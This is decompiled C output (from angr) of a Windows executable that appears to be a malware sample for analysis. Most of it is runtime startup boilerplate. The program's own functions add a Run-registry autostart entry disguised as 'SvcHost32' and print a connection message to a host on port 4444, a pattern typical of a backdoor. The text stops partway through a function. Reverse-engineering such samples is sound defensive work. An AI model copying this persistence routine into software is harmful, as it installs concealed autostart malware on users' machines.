/* decompiled by angr 10.0.8 from sample_01_plain.exe */

typedef struct st_140001010_0 {
    unsigned int field_0;
    char padding_4[20];
    unsigned short field_18;
    char padding_1a[90];
    unsigned int field_74;
    char padding_78[12];
    unsigned int field_84;
    char padding_88[96];
    unsigned int field_e8;
    char padding_ec[12];
    unsigned int field_f8;
} st_140001010_0;

extern unsigned short g_140000000;
extern int g_14000003c;
extern unsigned int g_140008050;
extern unsigned int g_14000c00c;
extern unsigned int g_14000c070;
extern unsigned int g_14000c074;
extern unsigned int g_14000c078;
extern unsigned int g_14000c080;
extern unsigned int g_14000c090;
extern unsigned int g_14000c0c0;

unsigned int sub_140001010(void)
{
    unsigned int v1;  // ecx
    st_140001010_0 *v2;  // rax
    unsigned int *v3;  // rax
    unsigned int *v4;  // rax

    v1 = 0;
    g_14000c078 = 1;
    g_14000c074 = 1;
    g_14000c070 = 1;
    if (g_140000000 == 23117)
    {
        v2 = (char *)&g_140000000 + g_14000003c;
        if (v2->field_0 == 17744)
        {
            if (v2->field_18 != 267)
            {
                if (v2->field_18 == 523 && v2->field_84 > 14)
                    v1 = v2->field_f8 != 0;
            }
            else
            {
                if (v2->field_74 > 14)
                    v1 = v2->field_e8 != 0;
            }
        }
    }
    g_14000c00c = v1;
    if (g_14000c090)
        __set_app_type(2);
    else
        __set_app_type(1);
    v3 = sub_140007410();
    *v3 = g_14000c0c0;
    v4 = sub_140007420();
    *v4 = g_14000c080;
    sub_1400016c0();
    if (g_140008050 == 1)
        sub_140001e30(sub_1400017a0);
    return 0;
}


extern unsigned int g_14000c004;
extern long long g_14000c018;
extern long long g_14000c020;
extern long long g_14000c028;
extern unsigned int g_14000c050;
extern unsigned int g_14000c060;

void sub_140001140(void)
{
    g_14000c004 = g_14000c060;
    __getmainargs(&g_14000c028, &g_14000c020, &g_14000c018, g_14000c050, &g_14000c004);
    return;
}


typedef struct st_140001190_2 {
    unsigned long long field_0;
} st_140001190_2;

typedef struct st_140001190_1 {
    void* field_0;
} st_140001190_1;

extern unsigned int g_14000c008;
extern unsigned int g_14000c00c;
extern int g_14000c010;
extern unsigned long long g_14000c018;
extern st_140001190_1 *g_14000c020;
extern int g_14000c028;
extern unsigned long long g_14000c040;
extern unsigned int g_14000c048;
extern unsigned long long g_14000c0d0;
extern st_140001190_2 *__imp___initenv;
extern long long g_14000e000;
extern long long g_14000e010;
extern long long g_14000e018;
extern long long g_14000e028;

int sub_140001190(void)
{
    unsigned long v1;  // gs
    unsigned long long v2;  // 4098
    unsigned long n;  // rsi
    void* ptr;  // rax
    unsigned long long v13;  // rbx
    void* *v14;  // rdi
    unsigned long long v3;  // rax
    unsigned int v4;  // edi
    unsigned long long v5;  // rdi
    void* *ptr1;  // rax
    void* *v7;  // r13
    void* *v8;  // r12
    unsigned long long i;  // rdi
    unsigned long long v10;  // rbx

    while (1)
    {
        v2 = InterlockedCompareExchange64(&g_14000c040, *(long long *)(*(long long *)(v1 + 48) + 8), 0);
        v3 = (0 == v2 ? 0 : v2);
        if (!v3)
        {
            v4 = 0;
            if (g_14000c048 == 1)
                goto LABEL_14000134f;
            goto LABEL_1400011f2;
        }
        else if (*(long long *)(*(long long *)(v1 + 48) + 8) != v3)
        {
            Sleep(1000);
        }
        else
        {
            v4 = 1;
            if (g_14000c048 == 1)
            {
LABEL_14000134f:
                _amsg_exit(31);
                if (g_14000c048 == 1)
                {
LABEL_140001364:
                    _initterm(&g_14000e000, &g_14000e010);
                    g_14000c048 = 2;
                    if (v4)
                        break;
LABEL_140001385:
                    InterlockedExchange64(&g_14000c040, 0);
                }
LABEL_140001211:
                if (v4)
                    break;
                else
                    goto LABEL_140001385;
            }
LABEL_1400011f2:
            if (g_14000c048)
            {
                g_14000c008 = 1;
            }
            else
            {
                g_14000c048 = 1;
                _initterm(&g_14000e018, &g_14000e028);
            }
            if (g_14000c048 == 1)
                goto LABEL_140001364;
            goto LABEL_140001211;
        }
    }
    sub_140001700(0, 2, 0);
    sub_140001a90();
    g_14000c0d0 = SetUnhandledExceptionFilter(sub_140001e40);
    sub_140007520(sub_140001000);
    sub_1400018a0();
    v5 = (g_14000c028 + 1) * 8;
    ptr1 = malloc(v5);
    v7 = g_14000c020;
    v8 = ptr1;
    if (g_14000c028 > 0)
    {
        i = v5 - 8;
        v10 = 0;
        do
        {
            n = strlen(*(long long *)((char *)v7 + v10)) + 1;
            ptr = malloc(n);
            *(void* *)((char *)v8 + v10) = ptr;
            v13 = v10 + 8;
            memcpy(ptr, *(long long *)((char *)v7 + v10), n);
            v10 = v13;
        } while (i != v10);
        v14 = i + (char *)v8;
    }
    else
    {
        v14 = v8;
    }
    *v14 = NULL;
    g_14000c020 = v8;
    sub_1400016a0();
    *(unsigned long long *)__imp___initenv = g_14000c018;
    g_14000c010 = sub_1400015a9();
    if (!g_14000c00c)
        exit(g_14000c010); /* do not return */
    if (g_14000c008)
        return g_14000c010;
    _cexit();
    return g_14000c010;
}


extern unsigned int g_14000c090;

int sub_1400013e0(void)
{
    g_14000c090 = 1;
    return sub_140001190();
}


extern unsigned int g_14000c090;

int _start(void)
{
    g_14000c090 = 0;
    return sub_140001190();
}


long long sub_140001440(unsigned long a0)
{
    return -((unsigned long long)_onexit() < 1);
}


long long sub_140001460(void)
{
    return sub_140001440(sub_140001470);
}


int sub_140001480(void* a0, unsigned long a1, unsigned long long a2, unsigned long long a3)
{
    char *v0;  // [bp-0x28]
    unsigned int v1;  // [bp-0x1c]
    unsigned long v3;  // [bp+0x10]
    unsigned long long v4;  // [bp+0x18]
    unsigned long long v5;  // [bp+0x20]

    v3 = a1;
    v4 = a2;
    v5 = a3;
    v0 = &v3;
    v1 = sub_1400026e0(sub_140007530(1), a0, v0);
    return v1;
}


extern unsigned long long g_140008000;
extern unsigned int g_140008008;

unsigned int sub_1400014d4(void)
{
    sub_140001480("[*] Connecting to %s (%s:%d)\n", *(long long *)&g_140008008, g_140008000, 4444);
    return 0;
}


extern void* g_140008018;

unsigned int sub_140001512(void)
{
    unsigned int v2;  // eax
    HKEY v0;  // [bp-0x10]

    RegOpenKeyExA(0xffffffff80000001, "Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_SET_VALUE, &v0);
    v2 = strlen(g_140008018);
    RegSetValueExA(v0, "SvcHost32", 0, REG_SZ, g_140008018, v2 + 1);
    RegCloseKey(v0);
    return 0;
}


unsigned int sub_1400015a9(unsigned long a0, unsigned long a1, unsigned long a2)
{
    sub_1400016a0();
    sub_140001512();
    sub_1400014d4();
    return 0;
}


typedef struct st_1400015d0_0 {
    unsigned long long field_0;
} st_1400015d0_0;

typedef struct st_1400015d0_1 {
    struct st_1400015d0_0 *field_0;
    struct st_1400015d0_0 *field_8;
} st_1400015d0_1;

extern st_1400015d0_1 *g_140008020;

unsigned long long * sub_1400015d0(void)
{
    unsigned long long *i;  // rax

    i = g_140008020->field_0;
    if (!i)
        return i;
    do
    {
        i();
        i = g_140008020->field_8;
        g_140008020 = &g_140008020->field_8;
    } while (i);
    return i;
}


typedef struct st_140001613_0 {
    unsigned long long field_0;
} st_140001613_0;

extern struct st_140001613_0 *g_140007c40[];

long long sub_140001613(void)
{
    unsigned long long v5;  // rsi
    unsigned long long v6;  // rbx
    unsigned int v7;  // ecx
    unsigned long long v8;  // rax
    unsigned long v10;  // rax
    unsigned long v11;  // rcx
    st_140001613_0 **i;  // rbx
    unsigned long v13;  // rcx
    unsigned long long v0;  // [bp-0x18]
    unsigned long long v1;  // [bp-0x10]
    char *v2;  // [bp-0x8]
    char v3;  // [bp+0x0]

    v2 = &v3;
    v1 = v5;
    v0 = v6;
    v7 = 0xffffffff;
    v8 = 0;
    do
    {
        v7 = v8;
        v8 = (unsigned int)v8 + 1;
    } while (g_140007c40[v8]);
    if (v7)
    {
        v10 = v7;
        v11 = v7 - 1;
        i = &g_140007c40[v10];
        v13 = v11;
        do
        {
            (*i)(v13);
            i = (char *)i - 8;
        } while (i != (v10 - v11) * 8 + 5368740920);
    }
    return sub_140001440(sub_1400015d0);
}


extern unsigned int g_14000c030;

void sub_1400016a0(void)
{
    if (g_14000c030)
        return;
    g_14000c030 = 1;
}


unsigned int sub_1400016d0(long long a0, unsigned long long a1)
{
    if ((unsigned int)a1 != 3 && (unsigned int)a1)
        return 1;
    sub_1400021a0(a0, a1);
    return 1;
}


typedef struct st_140001700_0 {
    unsigned long long field_0;
} st_140001700_0;

extern unsigned int g_140008040;
extern st_140001700_0 *g_14000e058;

unsigned int sub_140001700(long long a0, unsigned long long a1)
{
    st_140001700_0 **v1;  // rbx

    if (g_140008040 != 2)
        g_140008040 = 2;
    if ((unsigned int)a1 == 2)
    {
        v1 = &g_14000e058;
        return 1;
    }
    if ((unsigned int)a1 != 1)
        return 1;
    sub_1400021a0(a0, a1);
    return 1;
}


typedef struct FILE {
} FILE;

typedef struct st_1400017a0_0 {
    unsigned int field_0;
    char padding_4[4];
    char *field_8;
    double field_10;
    double field_18;
    double field_20;
} st_1400017a0_0;


unsigned int sub_1400017a0(st_1400017a0_0 *a0)
{
    char *v1;  // rbx
    FILE *v2;  // rax

    switch (a0->field_0)
    {
    case 1:
        v1 = "Argument domain error (DOMAIN)";
        break;
    case 2:
        v1 = "Argument singularity (SIGN)";
        break;
    case 3:
        v1 = "Overflow range error (OVERFLOW)";
        break;
    case 4:
        v1 = "The result is too small to be represented (UNDERFLOW)";
        break;
    case 5:
        v1 = "Total loss of significance (TLOSS)";
        break;
    case 6:
        v1 = "Partial loss of significance (PLOSS)";
        break;
    default:
        v1 = "Unknown error";
        break;
    }
    v2 = sub_140007530(2);
    fprintf(v2, "_matherr(): %s in %s(%g, %g)  (retval=%g)\n", v1, a0->field_8, a0->field_10, a0->field_18, a0->field_20);
    return 0;
}


void sub_1400018b0(char *a0, unsigned long a1, unsigned long long a2, unsigned long long a3)
{
    unsigned long long v7;  // rsi
    unsigned long long v8;  // rbx
    char *v0;  // [bp-0x20]
    unsigned long long v1;  // [bp-0x18]
    unsigned long long v2;  // [bp-0x10]
    unsigned long v4;  // [bp+0x10]
    unsigned long long v5;  // [bp+0x18]
    unsigned long long v6;  // [bp+0x20]

    v2 = v7;
    v1 = v8;
    v4 = a1;
    v5 = a2;
    v6 = a3;
    v0 = &v4;
    fwrite("Mingw-w64 runtime failure:\n", 1, 27, sub_140007530(2));
    vfprintf(sub_140007530(2), a0, v0);
    abort(); /* do not return */
}


typedef struct st_140001920_2 {
    char padding_0[8];
    unsigned int field_8;
    unsigned int field_c;
} st_140001920_2;

typedef struct st_140001920_1 {
    unsigned int field_0;
    char padding_4[28];
    struct st_140001920_2 *field_20;
} st_140001920_1;

typedef struct MEMORY_BASIC_INFORMATION {
    void* BaseAddress;
    void* AllocationBase;
    enum PAGE_PROTECTION_FLAGS AllocationProtect;
    UIntPtr RegionSize;
    enum VIRTUAL_ALLOCATION_TYPE State;
    enum PAGE_PROTECTION_FLAGS Protect;
    enum PAGE_TYPE Type;
} MEMORY_BASIC_INFORMATION;

typedef struct st_140001920_3 {
    unsigned long long field_0;
} st_140001920_3;

extern int g_14000c0a4;
extern void* g_14000c0a8;
extern st_140001920_3 *__imp_VirtualProtect;

unsigned long long * sub_140001920(unsigned long a0)
{
    unsigned long v2;  // rsi
    int v3;  // r9d
    unsigned long long *v12;  // rax
    unsigned long long *v13;  // rbx
    unsigned long long v15;  // r8
    unsigned long long v16;  // r9
    unsigned long long v17;  // r9
    unsigned long long v18;  // r8
    unsigned long long v19;  // r9
    unsigned long long *v4;  // rax
    unsigned int *v6;  // rdi
    unsigned long long v7;  // rbx
    st_140001920_1 *v8;  // rax
    unsigned long long v9;  // rax
    void* v10;  // rcx
    MEMORY_BASIC_INFORMATION v0;  // [bp-0x58]

    v2 = g_14000c0a4;
    if (g_14000c0a4 > 0)
    {
        v3 = 0;
        v4 = g_14000c0a8 + 24;
        do
        {
            if (a0 >= *v4 && a0 < *v4 + *(int *)(v4[1] + 8))
                return v4;
            v3 += 1;
            v4 += 5;
        } while (v3 != g_14000c0a4);
    }
    else
    {
        v2 = 0;
    }
    v6 = sub_1400023d0(a0);
    if (!v6)
        sub_1400018b0("Address %p has no image-section", a0, v18, v19); /* do not return */
    v7 = v2 * 40;
    v8 = g_14000c0a8 + v7;
    v8->field_20 = v6;
    v8->field_0 = 0;
    v9 = sub_140002510();
    v10 = v9 + v6[3];
    *(void* *)((char *)g_14000c0a8 + v7 + 24) = v10;
    if (!VirtualQuery(v10, &v0, 0x30))
        sub_1400018b0("  VirtualQuery failed for %d bytes at address %p", v6[2], *(long long *)((char *)g_14000c0a8 + v7 + 24), v17); /* do not return */
    v12 = (unsigned long long)v0.Protect;
    if ((unsigned int)(unsigned long long *)((char *)v12 - 4) & 0xfffffffb && (unsigned int)(unsigned long long *)((char *)v12 - 64) & 0xffffffbf)
    {
        v13 = v7 + g_14000c0a8;
        v13[1] = v0.BaseAddress;
        v13[2] = v0.RegionSize;
        v12 = __imp_VirtualProtect();
        if (!(unsigned int)v12)
            sub_1400018b0("  VirtualProtect failed with code 0x%x", (unsigned long long)GetLastError() & 0xffffffff, v15, v16); /* do not return */
    }
    g_14000c0a4 = g_14000c0a4 + 1;
    return v12;
}


extern unsigned int g_140009e60;
extern int g_14000c0a0;
extern int g_14000c0a4;
extern unsigned long long g_14000c0a8;

void* sub_140001a90(void)
{
    void* v4;  // rax
    long long v5;  // rcx
    unsigned long long v6;  // rax
    unsigned int *v7;  // rbx
    void* v8;  // rax
    char v0;  // [bp-0x88]

    if (!g_14000c0a0)
    {
        g_14000c0a0 = 1;
        sub_140002450();
        v6 = sub_1400026a0(v5);
        v7 = &g_140009e60;
        g_14000c0a4 = 0;
        rsp = (int)&(&v0)[-1 * v6];
        g_14000c0a8 = rsp + 48;
        v8 = NULL;
        return NULL;
    }
    return v4;
}


typedef struct st_140001dec_0 {
    unsigned long long field_0;
} st_140001dec_0;

extern st_140001dec_0 *g_14000c0b0;

double sub_140001dec(unsigned int a0, unsigned long long a1, double a2, double a3, unsigned long long a4)
{
    unsigned long long v5;  // xmm0lq
    unsigned int v0;  // [bp-0x38]
    unsigned long long v1;  // [bp-0x30]
    uint128_t v2;  // [bp-0x28]
    unsigned long long v3;  // [bp-0x18]

    if (!g_14000c0b0)
        return v5;
    v0 = a0;
    v1 = a1;
    v2 = CONCAT(a3, a2);
    v3 = a4;
    g_14000c0b0(&v0);
    return a4;
}


extern unsigned long long g_14000c0b0;

void sub_140001e30(unsigned long a0)
{
    g_14000c0b0 = a0;
    __setusermatherr();
    return;
}


typedef struct st_140001e40_0 {
    unsigned int field_0;
    char field_4;
} st_140001e40_0;

extern unsigned long long g_14000c0d0;

unsigned long long sub_140001e40(st_140001e40_0 **a0)
{
    unsigned int v1;  // eax
    unsigned long long *v2;  // rax
    unsigned long long *v3;  // rax
    unsigned long long *v4;  // rax

    v1 = *a0->field_0;
    if ((v1 & 0x20ffffff) == 541541187 && !(*a0->field_4 & 1))
        return 0xffffffff;
    if (v1 > 0xc0000096)
    {
LABEL_140001eb7:
        if (!g_14000c0d0)
            return 0;
        goto *((void *)(g_14000c0d0));
    }
    else if (v1 > 0xc000008b)
    {
        switch (v1)
        {
        case -1073741683: case -1073741682: case -1073741681: case -1073741680: case -1073741679: case -1073741677:
            v2 = signal(8, NULL);
            if (v2 != 0x1)
                goto LABEL_140001eae;
            signal(8, 0x1);
            sub_1400018a0();
            break;
        case -1073741676:
            v2 = signal(8, NULL);
            if (v2 != 0x1)
            {
LABEL_140001eae:
                if (!v2)
                    goto LABEL_140001eb7;
                v2(8);
                break;
            }
            else
            {
                signal(8, 0x1);
                break;
            }
        case -1073741674:
LABEL_140001eeb:
            v3 = signal(4, NULL);
            if (v3 != 0x1)
            {
                if (!v3)
                    goto LABEL_140001eb7;
                v3(4);
                break;
            }
            else
            {
                signal(4, 0x1);
                break;
            }
        default:
            break;
        }
    }
    else if (v1 == 0xc0000005)
    {
        v4 = signal(11, NULL);
        if (v4 == 0x1)
        {
            signal(11, 0x1);
            return 0xffffffff;
        }
        if (v4)
        {
            v4(11);
            return 0xffffffff;
        }
    }
    else if (v1 > 0xc0000005)
    {
        if (v1 == 0xc0000008)
            return 0xffffffff;
        if (v1 == 0xc000001d)
            goto LABEL_140001eeb;
        goto LABEL_140001eb7;
    }
    else if (v1 == 0x80000002)
    {
        return 0xffffffff;
    }
    return 0xffffffff;
}


typedef struct st_140002000_0 {
    unsigned int field_0;
    char padding_4[4];
    struct st_140002000_1 *field_8;
    struct st_140002000_0 *field_10;
} st_140002000_0;

typedef struct st_140002000_1 {
    unsigned long long field_0;
} st_140002000_1;

typedef struct LIST_ENTRY {
    struct LIST_ENTRY *Flink;
    struct LIST_ENTRY *Blink;
} LIST_ENTRY;

typedef struct CRITICAL_SECTION_DEBUG {
    unsigned short Type;
    unsigned short CreatorBackTraceIndex;
    struct CRITICAL_SECTION *CriticalSection;
    LIST_ENTRY ProcessLocksList;
    unsigned int EntryCount;
    unsigned int ContentionCount;
    unsigned int Flags;
    unsigned short CreatorBackTraceIndexHigh;
    unsigned short Identifier;
} CRITICAL_SECTION_DEBUG;

typedef struct CRITICAL_SECTION {
    struct CRITICAL_SECTION_DEBUG *DebugInfo;
    int LockCount;
    int RecursionCount;
    HANDLE OwningThread;
    HANDLE LockSemaphore;
    UIntPtr SpinCount;
} CRITICAL_SECTION;

extern st_140002000_0 *g_14000c0e0;
extern struct_g_14000c100 g_14000c100;

void sub_140002000(void)
{
    st_140002000_0 *v1;  // rbx
    st_140002000_0 *v2;  // rbx
    void* v3;  // rsi
    unsigned int v4;  // eax

    EnterCriticalSection(&g_14000c100.DebugInfo);
    v1 = g_14000c0e0;
    if (g_14000c0e0)
    {
        do
        {
            v2 = v1;
            v3 = TlsGetValue(v2->field_0);
            v4 = (unsigned long long)GetLastError();
            if (v3 && !v4)
                v2->field_8(v3);
            v1 = v2->field_10;
        } while (v2->field_10);
    }
    LeaveCriticalSection(&g_14000c100.DebugInfo);
    return;
}


typedef struct st_140002080_0 {
    unsigned int field_0;
    char padding_4[4];
    unsigned long long field_8;
    unsigned long long field_10;
} st_140002080_0;

typedef struct LIST_ENTRY {
    struct LIST_ENTRY *Flink;
    struct LIST_ENTRY *Blink;
} LIST_ENTRY;

typedef struct CRITICAL_SECTION_DEBUG {
    unsigned short Type;
    unsigned short CreatorBackTraceIndex;
    struct CRITICAL_SECTION *CriticalSection;
    LIST_ENTRY ProcessLocksList;
    unsigned int EntryCount;
    unsigned int ContentionCount;
    unsigned int Flags;
    unsigned short CreatorBackTraceIndexHigh;
    unsigned short Identifier;
} CRITICAL_SECTION_DEBUG;

typedef struct CRITICAL_SECTION {
    struct CRITICAL_SECTION_DEBUG *DebugInfo;
    int LockCount;
    int RecursionCount;
    HANDLE OwningThread;
    HANDLE LockSemaphore;
    UIntPtr SpinCount;
} CRITICAL_SECTION;

extern unsigned long long g_14000c0e0;
extern unsigned int g_14000c0e8;
extern struct_g_14000c100 g_14000c100;

unsigned int sub_140002080(unsigned int a0, unsigned long a1)
{
    st_140002080_0 *ptr;  // rbx
    unsigned long long v2;  // rax

    if (!g_14000c0e8)
        return 0;
    ptr = calloc(1, 24);
    if (!ptr)
        return 0xffffffff;
    ptr->field_8 = a1;
    ptr->field_0 = a0;
    EnterCriticalSection(&g_14000c100.DebugInfo);
    v2 = g_14000c0e0;
    g_14000c0e0 = ptr;
    ptr->field_10 = v2;
    LeaveCriticalSection(&g_14000c100.DebugInfo);
    return 0;
}


typedef struct st_140002100_0 {
    unsigned int field_0;
    char padding_4[12];
    struct st_140002100_0 *field_10;
} st_140002100_0;

typedef struct LIST_ENTRY {
    struct LIST_ENTRY *Flink;
    struct LIST_ENTRY *Blink;
} LIST_ENTRY;

typedef struct CRITICAL_SECTION_DEBUG {
    unsigned short Type;
    unsigned short CreatorBackTraceIndex;
    struct CRITICAL_SECTION *CriticalSection;
    LIST_ENTRY ProcessLocksList;
    unsigned int EntryCount;
    unsigned int ContentionCount;
    unsigned int Flags;
    unsigned short CreatorBackTraceIndexHigh;
    unsigned short Identifier;
} CRITICAL_SECTION_DEBUG;

typedef struct CRITICAL_SECTION {
    struct CRITICAL_SECTION_DEBUG *DebugInfo;
    int LockCount;
    int RecursionCount;
    HANDLE OwningThread;
    HANDLE LockSemaphore;
    UIntPtr SpinCount;
} CRITICAL_SECTION;

extern st_140002100_0 *g_14000c0e0;
extern unsigned int g_14000c0e8;
extern struct_g_14000c100 g_14000c100;

unsigned int sub_140002100(unsigned int a0)
{
    st_140002100_0 *ptr;  // rcx
    st_140002100_0 *v2;  // rdx
    st_140002100_0 *v3;  // rax

    if (!g_14000c0e8)
        return 0;
    EnterCriticalSection(&g_14000c100.DebugInfo);
    ptr = g_14000c0e0;
    if (g_14000c0e0)
    {
        v2 = NULL;
        while (1)
        {
            v3 = ptr->field_10;
            if (ptr->field_0 != a0)
            {
                if (!v3)
                    break;
                ptr = v3;
                v2 = ptr;
            }
            else
            {
                if (v2)
                    v2->field_10 = v3;
                else
                    g_14000c0e0 = v3;
                free(ptr);
                break;
            }
        }
    }
    LeaveCriticalSection(&g_14000c100.DebugInfo);
    return 0;
}


typedef struct st_1400021a0_0 {
    char padding_0[16];
    struct st_1400021a0_0 *field_10;
} st_1400021a0_0;

typedef struct LIST_ENTRY {
    struct LIST_ENTRY *Flink;
    struct LIST_ENTRY *Blink;
} LIST_ENTRY;

typedef struct CRITICAL_SECTION_DEBUG {
    unsigned short Type;
    unsigned short CreatorBackTraceIndex;
    struct CRITICAL_SECTION *CriticalSection;
    LIST_ENTRY ProcessLocksList;
    unsigned int EntryCount;
    unsigned int ContentionCount;
    unsigned int Flags;
    unsigned short CreatorBackTraceIndexHigh;
    unsigned short Identifier;
} CRITICAL_SECTION_DEBUG;

typedef struct CRITICAL_SECTION {
    struct CRITICAL_SECTION_DEBUG *DebugInfo;
    int LockCount;
    int RecursionCount;
    HANDLE OwningThread;
    HANDLE LockSemaphore;
    UIntPtr SpinCount;
} CRITICAL_SECTION;

extern st_1400021a0_0 *g_14000c0e0;
extern unsigned int g_14000c0e8;
extern struct_g_14000c100 g_14000c100;

unsigned int sub_1400021a0(unsigned long a0, unsigned int a1)
{
    st_1400021a0_0 *v1;  // rbx
    st_1400021a0_0 *ptr;  // rbx
    st_1400021a0_0 *v3;  // rbx

    if (a1 == 2)
    {
        sub_1400018a0();
        return 1;
    }
    else if (a1 <= 2)
    {
        if (a1)
        {
            if (!g_14000c0e8)
                InitializeCriticalSection(&g_14000c100.DebugInfo);
            g_14000c0e8 = 1;
            return 1;
        }
        else
        {
            if (g_14000c0e8)
                sub_140002000();
            if (g_14000c0e8 != 1)
                return 1;
            v1 = g_14000c0e0;
            if (g_14000c0e0)
            {
                do
                {
                    ptr = v1;
                    v3 = ptr->field_10;
                    free(ptr);
                    v1 = v3;
                } while (ptr->field_10);
            }
            g_14000c0e0 = 0;
            g_14000c0e8 = 0;
            DeleteCriticalSection(&g_14000c100.DebugInfo);
            return 1;
        }
    }
    else
    {
        if (a1 != 3)
        {
            return 1;
        }
        else if (!g_14000c0e8)
        {
            return 1;
        }
        else
        {
            sub_140002000();
            return 1;
        }
    }
}


unsigned int sub_1400022a0(void* a0)
{
    void* v1;  // rcx

    if (*(short *)a0 != 23117)
        return 0;
    v1 = a0 + (int)a0[60];
    if (*(int *)v1 == 17744)
        return (short)v1[24] == 523;
    return 0;
}


typedef struct st_1400022d0_0 {
    char padding_0[6];
    unsigned short field_6;
    char padding_8[12];
    unsigned short field_14;
    char padding_16[38];
    int field_3c;
} st_1400022d0_0;

typedef struct st_1400022d0_1 {
    char padding_0[8];
    unsigned int field_8;
} st_1400022d0_1;

st_1400022d0_1 * sub_1400022d0(st_1400022d0_0 *a0, unsigned long a1)
{
    st_1400022d0_0 *v1;  // rcx
    unsigned int v2;  // r8d
    st_1400022d0_1 *v3;  // rax
    st_1400022d0_1 *v4;  // rax
    unsigned long v5;  // r8

    v1 = &a0->padding_0[a0->field_3c];
    v2 = v1->field_6;
    v3 = &v1->padding_0[v1->field_14 + 24];
    if ((unsigned short)v2)
    {
        v4 = v3;
        do
        {
            v5 = *(int *)&v4[1].padding_0[0];
            if (a1 >= v5 && a1 < (unsigned int)v5 + v4->field_8)
                return v4;
            v4 = &v4[3].padding_0[4];
        } while (v4 != (char *)v3 + 40 * v2);
    }
    return NULL;
}


typedef struct st_140002320_0 {
    unsigned int field_0;
    char padding_4[2];
    unsigned short field_6;
    char padding_8[12];
    unsigned short field_14;
    char padding_16[2];
    unsigned short field_18;
} st_140002320_0;

extern unsigned short g_140000000;
extern unsigned int g_14000003c;

char * sub_140002320(char *a0)
{
    st_140002320_0 *v1;  // rax
    char *v2;  // rbx
    unsigned int v3;  // edx
    char *v4;  // rbx

    if (strlen(a0) > 8)
    {
        return NULL;
    }
    else if (g_140000000 == 23117)
    {
        v1 = g_14000003c + (char *)&g_140000000;
        if (v1->field_0 != 17744)
        {
            return NULL;
        }
        else if (v1->field_18 == 523)
        {
            v2 = (char *)v1 + v1->field_14 + 24;
            v3 = v1->field_6;
            if (!(unsigned short)v3)
                return NULL;
            v4 = v2;
            while (strncmp(v4, a0, 8))
            {
                v4 += 40;
                if (v4 == &v2[40 * v3])
                    return NULL;
            }
            return v4;
        }
        else
        {
            return NULL;
        }
    }
    else
    {
        return NULL;
    }
}


typedef struct st_1400023d0_1 {
    unsigned int field_0;
    char padding_4[2];
    unsigned short field_6;
    char padding_8[12];
    unsigned short field_14;
    char padding_16[2];
    unsigned short field_18;
} st_1400023d0_1;

typedef struct st_1400023d0_0 {
    char padding_0[8];
    unsigned int field_8;
} st_1400023d0_0;

extern unsigned short g_140000000;
extern unsigned int g_14000003c;

st_1400023d0_0 * sub_1400023d0(unsigned long long a0)
{
    st_1400023d0_1 *v1;  // r8
    unsigned long long v2;  // rcx
    st_1400023d0_0 *v3;  // rax
    unsigned int v4;  // r8d
    st_1400023d0_0 *v5;  // rax
    unsigned long long v6;  // r8

    if (g_140000000 != 23117)
        return NULL;
    v1 = g_14000003c + (char *)&g_140000000;
    if (v1->field_0 != 17744)
    {
        return NULL;
    }
    else if (v1->field_18 != 523)
    {
        return NULL;
    }
    else
    {
        v2 = a0 - (char *)&g_140000000;
        v3 = (char *)v1 + v1->field_14 + 24;
        v4 = v1->field_6;
        if (!(unsigned short)v4)
            return NULL;
        v5 = v3;
        while (1)
        {
            v6 = *(int *)&v5[1].padding_0[0];
            if (v2 >= v6 && v2 < (unsigned int)v6 + v5->field_8)
                return v5;
            v5 = &v5[3].padding_0[4];
            if (v5 == (char *)v3 + 40 * v4)
                return NULL;
        }
    }
}


typedef struct st_140002450_0 {
    unsigned int field_0;
    char padding_4[2];
    unsigned short field_6;
    char padding_8[16];
    unsigned short field_18;
} st_140002450_0;

extern unsigned short g_140000000;
extern int g_14000003c;

unsigned int sub_140002450(void)
{
    st_140002450_0 *v1;  // rax

    if (g_140000000 != 23117)
        return 0;
    v1 = (char *)&g_140000000 + g_14000003c;
    if (v1->field_0 != 17744)
    {
        return 0;
    }
    else if (v1->field_18 != 523)
    {
        return 0;
    }
    else
    {
        return v1->field_6;
    }
}


typedef struct st_140002490_1 {
    unsigned int field_0;
    char padding_4[2];
    unsigned short field_6;
    char padding_8[12];
    unsigned short field_14;
    char padding_16[2];
    unsigned short field_18;
} st_140002490_1;

typedef struct st_140002490_0 {
    char padding_0[39];
    char field_27;
} st_140002490_0;

extern unsigned short g_140000000;
extern unsigned int g_14000003c;

st_140002490_0 * sub_140002490(unsigned long long a0)
{
    st_140002490_1 *v1;  // rdx
    unsigned int v2;  // r8d
    st_140002490_0 *v3;  // rax
    st_140002490_0 *v4;  // rax

    if (g_140000000 != 23117)
        return NULL;
    v1 = g_14000003c + (char *)&g_140000000;
    if (v1->field_0 != 17744)
    {
        return NULL;
    }
    else if (v1->field_18 != 523)
    {
        return NULL;
    }
    else
    {
        v2 = v1->field_6;
        v3 = (char *)v1 + v1->field_14 + 24;
        if (!(unsigned short)v2)
            return NULL;
        v4 = v3;
        while (1)
        {
            if (v4->field_27 & 32)
            {
                if (!a0)
                    return v4;
                a0 -= 1;
            }
            v4 += 1;
            if (&v3[v2] == v4)
                return NULL;
        }
    }
}


typedef struct st_140002510_0 {
    unsigned int field_0;
    char padding_4[20];
    unsigned short field_18;
} st_140002510_0;

extern unsigned short g_140000000;
extern unsigned int g_14000003c;

unsigned long long sub_140002510(void)
{
    st_140002510_0 *v1;  // rcx

    if (g_140000000 != 23117)
        return 0;
    v1 = g_14000003c + (char *)&g_140000000;
    if (v1->field_0 != 17744)
    {
        return 0;
    }
    else if (v1->field_18 == 523)
    {
        return &g_140000000;
    }
    else
    {
        return 0;
    }
}


typedef struct st_140002550_0 {
    unsigned int field_0;
    char padding_4[2];
    unsigned short field_6;
    char padding_8[12];
    unsigned short field_14;
    char padding_16[2];
    unsigned short field_18;
} st_140002550_0;

typedef struct st_140002550_1 {
    char padding_0[8];
    unsigned int field_8;
} st_140002550_1;

extern unsigned short g_140000000;
extern unsigned int g_14000003c;

unsigned int sub_140002550(unsigned long long a0)
{
    st_140002550_0 *v1;  // r8
    unsigned long long v2;  // rcx
    unsigned int v3;  // r9d
    st_140002550_1 *v4;  // rdx
    st_140002550_1 *v5;  // rdx
    unsigned long long v6;  // r8

    if (g_140000000 != 23117)
        return 0;
    v1 = g_14000003c + (char *)&g_140000000;
    if (v1->field_0 != 17744)
    {
        return 0;
    }
    else if (v1->field_18 != 523)
    {
        return 0;
    }
    else
    {
        v2 = a0 - (char *)&g_140000000;
        v3 = v1->field_6;
        v4 = (char *)v1 + v1->field_14 + 24;
        if (!(unsigned short)v3)
            return 0;
        v5 = v4;
        while (1)
        {
